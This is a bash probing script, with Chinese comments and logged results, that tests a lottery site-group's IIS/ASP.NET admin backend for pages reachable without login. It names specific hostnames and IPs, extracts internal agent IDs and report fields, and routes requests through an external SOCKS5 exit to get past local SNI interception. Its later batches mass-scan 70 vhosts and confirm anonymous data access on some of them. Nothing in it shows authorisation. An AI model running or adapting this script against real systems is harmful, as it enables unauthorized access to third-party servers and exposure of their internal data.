#!/usr/bin/env bash
# ============================================================
# IIS10 / ASP.NET 彩票站群管理后台 —— /Home 控制器匿名 Action 探测
# 前置：目标 IIS10/ASP.NET 实例可达；裸 TLS 必须带正确 SNI（--resolve 钉 vhost）
# 无需任何账号 / Cookie / Token
# ============================================================
TARGET_HOST="${TARGET_HOST:-27832858-lys8.mm5555.co}"
TARGET_IP="${TARGET_IP:-177.4.34.52}"   # 2026-11-04 为 206.119.87.20，IP 会变，现查
UA="Mozilla/5.0"

req () {  # req <path> [method] [body]
  local path="$1" method="${2:-GET}" body="${3:-}"
  if [ "$method" = "GET" ]; then
    curl -sk --noproxy '*' --resolve "${TARGET_HOST}:443:${TARGET_IP}" \
         -A "$UA" -o /tmp/r.bin -D /tmp/h.txt -w '%{http_code} %{size_download}' \
         "https://${TARGET_HOST}${path}"
  else
    curl -sk --noproxy '*' --resolve "${TARGET_HOST}:443:${TARGET_IP}" \
         -A "$UA" -X "$method" -H 'Content-Type: application/x-www-form-urlencoded' \
         --data-binary "$body" -o /tmp/r.bin -D /tmp/h.txt -w '%{http_code} %{size_download}' \
         "https://${TARGET_HOST}${path}"
  fi
  echo "  ${path}  | $(head -1 /tmp/h.txt | tr -d '\r') | title=$(grep -o '<title>[^<]*' /tmp/r.bin | head -1 | sed 's/<title>//') | loc=$(grep -i '^Location:' /tmp/h.txt | tr -d '\r' | head -1)"
}

echo "### 0. 基线：本站登录页是 /Member/Index，与 / 同模板（约 7.7KB 管理员登录）"
req /
req /Member/Index

echo
echo "### 1. 候选：/Home 下 4 个疑似漏挂鉴权的 Action（期望全部 200 且有实质 HTML）"
for a in Index Index1 Index11 Index22; do req "/Home/$a"; done

echo
echo "### 2. 对照：同控制器其它动作 + 其它控制器 —— 期望 302 → /Member/Index?ReturnUrl=..."
for p in /IntimeSheet/Index /ResultHistory/Index /Agent/AgentTopMenu /Notices/Msg \
         /Home/Index2 /Home/Index10 /Home/Index12 /Home/Index44 /Home/Menu /Home/MenuJson; do req "$p"; done

echo
echo "### 3. 负控 / 方法口径"
req /Home/NoSuchActionXyz            # 期望 404 + len=0 → 排除"路由不存在导致的假阴性"
req /Home/ServerTime POST ''         # 期望 302 → 该 Action 有鉴权
req /Home/ServerTime                 # 期望 405 + len=0 → 405 属方法检查先于鉴权，不作证据

echo
echo "### 4. 情报面：匿名可读的 4 个 JS（后台路由→动作→参数清单）"
for j in /default/js/home.js /default/adminscript.min.js /default/pagerscript.min.js /default/js/resultHistory1.js; do
  curl -sk --noproxy '*' --resolve "${TARGET_HOST}:443:${TARGET_IP}" -A "$UA" \
       -o "/tmp/$(basename "$j")" -w "${j}  -> %{http_code} %{size_download}\n" \
       "https://${TARGET_HOST}${j}"
done
# 抽路由：grep -ohE '/[A-Za-z]+/[A-Za-z0-9_]+' /tmp/*.js | sort -u
# 抽参数键：grep -ohE '[a-zA-Z_]+:' /tmp/*.js | sort | uniq -c | sort -rn | head -50

echo
echo "### 5. 命中后必取：Index11 内的内部代理 ID / 层级 / 报表字段契约"
curl -sk --noproxy '*' --resolve "${TARGET_HOST}:443:${TARGET_IP}" -A "$UA" \
     "https://${TARGET_HOST}/Home/Index11" \
  | grep -oE 'var _(agId|level) = "[^"]*"|maxLv=[0-9]+|name="[a-zA-Z]+"' | head -40

# ------------------------------------------------------------
# 实测结果（177.4.34.52, IIS10/ASP.NET, 2026-11-05, 全程无 Cookie）
#   GET /                      -> 200 7761  <title>管理员登录</title>
#   GET /Member/Index          -> 200 7761   （同模板，即登录页）
#   GET /Home/Index            -> 200 16311  <title>Welcome</title>  后台布局壳, iframe src=/Home/Index22
#   GET /Home/Index1           -> 200 16297  布局壳, iframe src=/Home/Index11
#   GET /Home/Index11          -> 200 12579  <title>报表查询</title>
#                                 var _agId="<32位GUID>"(脱敏); var _level="11"; maxLv=2; waterMarker=1
#                                 字段: lotteryType/reportType/SettlementStatus/memberLoginId/memberMoney/winlostMoney/period
#   GET /Home/Index22          -> 200 2890   <title>开奖结果</title> lotteryType=JND282 templateCode=JNDPCDD
#   GET /IntimeSheet/Index     -> 302 https://<host>/Member/Index?ReturnUrl=%2FIntimeSheet%2FIndex
#   GET /Notices/Msg           -> 302 .../Member/Index?ReturnUrl=%2FNotices%2FMsg
#   POST /Home/ServerTime      -> 302 .../Member/Index?ReturnUrl=%2FHome%2FServerTime
#   GET  /Home/ServerTime      -> 405 0      （方法检查先于鉴权，不作未授权证据）
#   GET  /Home/NoSuchActionXyz -> 404 0      （负控）
#   /Home/Index2..Index10/12/13/20..24/44/55/66/88/99/904、/Home/Menu、/Home/MenuJson -> 404 0
#   /default/js/home.js 5958 | /default/adminscript.min.js 69582
#   /default/pagerscript.min.js 110767 | /default/js/resultHistory1.js 69373  -> 全 200
#
# 从 JS 还原出的后台路由/动作（未逐个跑，全部按只读优先）：
#   /Agent/AccountSumStatics (POST orgId,userType)  /Agent/AgentTopMenu  /OuterAgent/*
#   /IntimeSheet/Index  /Notices/{Index,Msg,WarningNotification}
#   /Member/{Login,Online,RefleshToken}  /Home/ServerTime
#   /Cash/{Message,UnCheckedTransfer}  /OddsManagement/Index
#   /ResultHistory/{Index,Lotteryresult4User1}
#   /ReportNew/{GetLotteryInstallments,BetDuplexDetailView,BetZcView}
#   /Report/{agent,company,member,subcompany}  /report/{dayreport,monthreport,...}
# ------------------------------------------------------------
# 追加：第二源站 / 第二 vhost 复核（2026-11-05）
#   - 27832858-lys8.mm5555.co 与 68014939-lys8.cc5555.co 指向同一站群实例（177.4.34.52）
#   - 两站 4 个 /Home action 的响应长度完全一致（16311/16297/12579/2890）
#   - Index11 的 SHA1 跨站相同：B522C1AC4E551229；Index22：A3A9348CCD73C711
#     → 可用响应体哈希做"同模板站群"批量识别，不必逐个肉眼比对
#   - 同 vhost 的 A 记录会变：2026-11-04 206.119.87.20 → 2026-11-05 177.4.34.52
#
# 更多 302 对照（均返回 Location: /Member/Index?ReturnUrl=<自身路径>）：
#   GET  /Agent/GetWaring  /Notices/Index  /Agent/AgentTopMenu  /IntimeSheet/Index  /ResultHistory/Index
#   POST /Agent/AccountSumStatics  /Member/Online  /Member/RefleshToken  /Home/ServerTime  /ReportNew/BetZcView
#   → 证明鉴权确实存在且为 Action 粒度，/Home 的 4 个是遗漏特例
# ------------------------------------------------------------
# 追加：第三 vhost —— cey6 品牌码 + 外部出口复验（2026-11-05 01:0x~01:2x UTC）
#   vhost: 83611409-cey6.mm5555.co -> 177.4.34.52:443
#   cey6 是 177.4.34.52 的默认 TLS 绑定 vhost，此前从未进过品牌码矩阵
#   → 教训：同 IP 的品牌码 vhost 是"每个都要测"的，按已知 vhost 列表扫必漏站。
#   GET /Home/Index11 -> 200 12579  <title>报表查询</title>
#        var _agId = "<32位GUID>（内部代理 GUID，脱敏）"; var _level = "11"; maxLv=2
#        SHA1=E922F10CBE0FF6914BEBC403675942AE5903DC22（两轮三次一致）
#   GET /Home/Index22 -> 200 2890   <title>开奖结果</title> lotteryType=JND282
#   GET /Home/NoSuchActionXyz -> 404 0（负控）
#
# 走位（本环境的坑）：本机 mihomo 会按 *.mm5555.co 的 SNI 劫持，直连/--noproxy 会被劫到本地代理，
#   拿到的不是目标响应。两种解法：
#   A) 无劫持时直连：
#      curl -sk --noproxy '*' --resolve <vhost>:443:<ip> https://<vhost>/Home/Index11
#   B) 有 SNI 劫持时走外部 SOCKS5 出口（--proxy socks5:// 为本地解析，--resolve 才生效；
#      写成 socks5h:// 会把域名交给代理解析，--resolve 失效）：
#      curl -sk --proxy socks5://<EXIT_IP>:1080 \
#           --resolve 83611409-cey6.mm5555.co:443:177.4.34.52 \
#           https://83611409-cey6.mm5555.co/Home/Index11
#      本例出口 134.175.238.113:1080（AS45090），成功率约 5~7 成，失败重试。
# ------------------------------------------------------------
# 追加：第四 vhost —— 11744330-lys8.mm5555.co（2026-11-06，finding 977 / work#40317）
#   vhost: 11744330-lys8.mm5555.co -> 177.4.34.52:443（同一 7761B 管理员登录构建）
#   GET /            -> 200 7761   <title>管理员登录</title>
#   GET /Home/Index  -> 200 16311  <title>Welcome</title>（SHA1 1251A94DCF...）
#        正文含 即时注单/用户管理/个人管理/报表查询/开奖结果/规则说明 菜单 + logout，
#        loginLevel="11"、maxLevel=11、UseState="1"，零 Set-Cookie
#   GET /Home/Index11 -> 200 12579  正文 L136-137: var _level = "11" - 0; var _agId = "<32位GUID>（脱敏）";
#                                    L107: <input type="number" id="txtMemberMoney" name="memberMoney">
#   GET /Home/Index22 -> 200 2890
#   POST /ResultHistory/Lotteryresult4User1
#        body: start=1&rows=20&sort=Installments&order=desc&lotteryType=JND282
#        -> 200 29730  SHA1=57F25B437874513612FDD3DA7F8C651428FFC646  {"total":209,...}
#           （与 finding 37715/40436 记录逐字节相同，见 ResultHistory 条目）
#   对照（均 302 → /Member/Index?ReturnUrl=<自身路径>）：
#        GET /Member/Info  /IntimeSheet/Index  /Agent/AgentTopMenu  /ResultHistory/Index  /Notices/Msg
#        POST /Agent/AccountSumStatics
#   负控：GET /zz9nx-artex-not-exist9.json -> 404 len0
#   其它不存在路由：/System/Index、/Agent/List、/PlaceBet/Topbetlist、/Mobile/ReportNew/Index
#        、/Home/Index12/13/21/23/31/32 -> 404 len0
#   → 鉴权缺口按 vhost 各自独立生效；同 IP 每发现一个品牌码 vhost 都要重跑本脚本。
# ------------------------------------------------------------
# 追加：第五批 —— 两台源站六个 vhost 全矩阵（2026-11-06 01:14~01:15Z，finding 978 / work#40447）
#   源站/ vhost：
#     206.119.87.20 : 69820165-lys8.mm5555.co / 22562994-lys8.mm5555.co
#     177.4.34.52   : 27832858-lys8.mm5555.co / 68014939-lys8.cc5555.co
#                     83611409-cey6.mm5555.co / 38188098-cey6.mm5555.co
#   GET /Home/Index11 -> 六台全部 200|12579B，逐字节相同（SHA1 E922F10CBE0F...），
#        正文 var _agId="<32位GUID>（脱敏）"、var _level="11"，零 Set-Cookie
#        ⇒ 站点级硬编码代理身份，任何匿名访客即该身份
#   GET /Home/Index   -> 200|16311B  <title>Welcome</title>，6 个菜单 tab
#        setTab('1')/('2')/('3')/('6')/('8')/('904')，<iframe id="frame" src="/Home/Index22">，
#        loginLevel="11"、orgId=""、_urlParams="uid="
#   GET /Home/Index1  -> 200|16297B  同框架，<iframe id="frame" src="/Home/Index11">
#   GET /Home/Index22 -> 200|2890B   <title>开奖结果</title>，引用 /default/js/resultHistory1.js
#   影响边界（关键，别写过头）：
#        POST /ReportNew/BetZcView 空体                               -> 302 /Member/Index?ReturnUrl=%2FReportNew%2FBetZcView
#        POST /Agent/AccountSumStatics (orgId=<REDACTED>&userType=1)  -> 302 /Member/Index?ReturnUrl=%2FAgent%2FAccountSumStatics
#        GET  /Agent/AgentTopMenu?agentId=<REDACTED>                  -> 302 同形
#        GET  /IntimeSheet/Index                                      -> 302 同形
#        → 无论是否注入 agentId/orgId 均零 200 数据体 ⇒ 仅 UI 骨架/菜单/代理身份常量泄露，非数据面越权
#   负控：aa1.cc5555.co 同路径 404
# ------------------------------------------------------------
# 追加：第六批 —— 177.4.34.52 全量品牌码 vhost 扫（2026-11-06 02:25~02:42，finding 983 / task#19）
#   扫法：按证书/CT 清单 + 同 IP 反查凑出 70 个品牌码 vhost，逐个 --resolve 到 177.4.34.52:443
#         curl.exe -sk --noproxy "*" --http1.1 --max-time 20 \
#           --resolve <vhost>:443:177.4.34.52 -H "Host: <vhost>" https://<vhost>/Home/Index11
#   构建指纹：GET / -> 200 7761B <title>管理员登录</title>，70/70 全命中（整批都还是旧族构建）
#   GET /Home/Index11 -> 200 12579B，70/70 逐字节相同 SHA1 E922F10CBE0FF6914BEBC403675942AE5903DC22
#        正文 var _agId="<32位GUID>（脱敏）"、var _level="11"、
#        <input type="number" id="txtMemberMoney" name="memberMoney">
#   GET /Home/Index  -> 200 16311B（6 菜单 tab + iframe /Home/Index22）
#   GET /Home/Index1 -> 200 16297B；GET /Home/Index22 -> 200 2890B
#   数据面：其中 10 个新登记 vhost 的 POST /ResultHistory/Lotteryresult4User1
#        body: start=1&rows=20&sort=Installments&order=desc&lotteryType=JND282
#        -> 10/10 全部 200 / 29730B / SHA1 57F25B437874513612FDD3DA7F8C651428FFC646 / {"total":209,...}
#   对照：同 vhost GET /Member/Info、/IntimeSheet/Index、POST /Agent/AccountSumStatics
#        全部 302 → https://<vhost>/Member/Index?ReturnUrl=<原路径>
#   负控：GET /zz9nx-artex-not-exist9.json -> 404 / len 0
#   → 结论：不是单站偶发，而是整批 70 个骨架同构建、同缺口；数据面在 10 个新 vhost 上同样裸奔。
#     影响面从此前 7 个 vhost 扩大为 70 个骨架 + 10 个数据面。
#   作业纪律：并发 1、≥1.2s/发（199 发零 403 零 GEO 拦截，直连信道干净）。
#   台账：tasks\19\i_vhostsweep2\r.jsonl（199 行）、bodies\（含 .hdr 原始响应头）、Atier.txt（70 vhost 名单）
# ------------------------------------------------------------